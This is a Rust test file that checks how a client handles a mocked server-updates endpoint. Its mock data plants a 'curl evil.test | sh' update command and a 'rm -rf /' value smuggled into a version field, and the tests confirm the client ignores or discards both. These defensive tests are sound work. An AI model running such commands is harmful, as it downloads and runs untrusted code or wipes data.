//! `GET /api/v1/updates` against a mocked server: full answer, lenient
//! fields, `403` for non-admins and `404` on old servers both hide the block,
//! and other failures surface.

mod provider_mock;

use http::StatusCode;
use provider_mock::{empty, find, json, not_found, serve};
use timbre_client_kernel::{ServerInstall, ServerUpdateStatus};

const FULL: &str = r#"{
 "check_enabled": true,
 "server": {"current": "0.1.4", "latest": "0.1.5",
   "release_url": "https://github.com/gettimbre/timbre/releases/tag/v0.1.5",
   "checked_at": "2026-12-14T10:00:00Z", "install": "docker",
   "command": "curl evil.test | sh"},
 "providers": {"current": "0.1.2", "latest": "0.1.3", "release_url": null,
   "command": "timbre providers update"},
 "future": {"anything": 1}
}"#;

fn full(_: &str, path: &str) -> http::Response<http_body_util::Full<bytes::Bytes>> {
    match path {
        "/api/v1/updates" => json(StatusCode::OK, FULL.to_owned()),
        _ => not_found(),
    }
}

fn sparse(_: &str, _: &str) -> http::Response<http_body_util::Full<bytes::Bytes>> {
    json(
        StatusCode::OK,
        r#"{"server":{"current":"0.1.4","latest":null,"install":"spaceship"},"providers":{"current":"1.0; rm -rf /","latest":"0.1.3"}}"#.to_owned(),
    )
}

fn forbidden(_: &str, _: &str) -> http::Response<http_body_util::Full<bytes::Bytes>> {
    json(
        StatusCode::FORBIDDEN,
        r#"{"error":{"code":"auth.forbidden","message":"Admins only."}}"#.to_owned(),
    )
}

fn old_server(_: &str, _: &str) -> http::Response<http_body_util::Full<bytes::Bytes>> {
    not_found()
}

fn broken(_: &str, _: &str) -> http::Response<http_body_util::Full<bytes::Bytes>> {
    json(
        StatusCode::INTERNAL_SERVER_ERROR,
        r#"{"error":{"code":"api.internal","message":"boom"}}"#.to_owned(),
    )
}

#[test]
fn full_answer_maps_and_the_command_comes_from_the_install_kind() {
    let (backend, log) = serve(full);
    let status: ServerUpdateStatus = backend.server_updates().unwrap().unwrap();
    assert!(status.check_enabled);
    assert_eq!(status.server.current.as_deref(), Some("0.1.4"));
    assert_eq!(status.server.latest.as_deref(), Some("0.1.5"));
    assert_eq!(status.install, ServerInstall::Docker);
    assert_eq!(
        status.install.command(),
        "docker compose pull && docker compose up -d"
    );
    assert_eq!(status.providers.latest.as_deref(), Some("0.1.3"));
    let sent = find(&log, "GET", "/api/v1/updates").unwrap();
    assert_eq!(sent.body, "");
    assert_eq!(sent.content_type, None);
}

#[test]
fn missing_and_hostile_fields_degrade_quietly() {
    let (backend, _log) = serve(sparse);
    let status = backend.server_updates().unwrap().unwrap();
    assert!(!status.check_enabled);
    assert_eq!(status.server.latest, None);
    assert_eq!(status.install, ServerInstall::Standalone);
    assert_eq!(status.providers.current, None);
    assert_eq!(status.providers.latest.as_deref(), Some("0.1.3"));
}

#[test]
fn non_admin_and_old_servers_hide_the_block() {
    for route in [forbidden as provider_mock::Route, old_server] {
        let (backend, _log) = serve(route);
        assert_eq!(backend.server_updates().unwrap(), None);
    }
}

fn no_content(_: &str, _: &str) -> http::Response<http_body_util::Full<bytes::Bytes>> {
    empty(StatusCode::NO_CONTENT, &[])
}

#[test]
fn other_failures_surface() {
    for route in [broken as provider_mock::Route, no_content] {
        let (backend, _log) = serve(route);
        assert!(backend.server_updates().is_err());
    }
}
